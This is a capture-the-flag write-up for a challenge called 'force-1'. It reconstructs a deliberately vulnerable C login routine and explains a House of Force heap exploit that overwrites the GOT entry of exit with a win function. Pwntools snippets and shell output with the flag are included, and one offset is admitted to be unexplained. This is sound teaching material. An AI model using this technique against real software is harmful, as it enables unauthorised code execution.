# force-1

After some static analysis in Binary Ninja, we can determine that the vulnerable function `login()` likely looked very similar to this:

```c
void login() {
    printf("<<< Setting up secure memory at %p\n", sbrk(0));
    
    char* username = malloc(0x80);
    printf("Enter your username >>> ");
    gets(username);
    
    uint64_t len;
    scanf("%llu", &len);
    
    if (len < 14) {
        puts("<<< Sorry, terminating program.");
        puts("<<< Everyone knows 14 characters are the best security method.");
    
        exit(0);
    }
    
    char* password = malloc(len);
    printf("Enter your password >>> ");
    gets(password);
    
    puts("<<< Sorry store is still in beta state.");
    
    char* complaint = malloc(0x80);
    printf("Leave a complaint >>> ");
    gets(complaint);
    
    exit(0);
}
```

Upon running the program, we're greeted with the following prompt:

```
--------------------------------------------------------------------------------
 House of Drums E-Store v31.337
--------------------------------------------------------------------------------
<<< Setting up secure memory at 0x1f5b000
Enter your username >>>
```

We can immediately notice the obvious heap leak, and keep a note of that for later.

The first thing we're interested in here is the first call to `gets()` allowing us to overflow the `username` variable into the top chunk of the heap.  Specifically, we want to overflow this such that we can assign a massively huge value to the top chunk's size field.

```py
p.sendline(cyclic(0x88) + p64(0xfffffffffffffff1))
```

The next vulnerability we want to exploit is the unbounded user-controlled parameter on the second call to `malloc()`.  When allocating memory in the heap, the top chunk will move forward to keep track of where the wilderness is.  The next call to `malloc()` would then take space out of the wilderness starting at the address of the top chunk.

With an absurdly large size field on the top chunk and a user-controlled parameter to `malloc()`, we have an arbitrary write primitive.  Let's use this to overwrite the GOT address of `exit()` with the address of the win function `admin()`.

I calculated the size of the user-controlled `malloc()` like so:

```py
top_chunk = int(p.recvline().strip(), 16) + 0x80 + 0x10
size = e.got['exit'] - top_chunk - 0x270 # Not sure why -0x270 is needed
p.sendline(b'%i' % size)
```

After a third call to `malloc()`, `complaint` will point to `e.got['exit']`.  Submitting the bytes for`e.sym['admin']` as a complaint gives us a shell.

```py
p.sendline(p64(e.sym['admin']))
```

```
[*] Heap leaked at: 0x1ac1000
[*] Top chunk: 0x1ac1090
[*] Switching to interactive mode
Enter your username >>> Password Length >>> Enter your password >>> <<< Sorry store is still in beta state.
Leave a complaint >>> $ cat flag.txt
flag{W41t_a_2nd_l3t_M3_c4Tch_my_BR3ath}
```
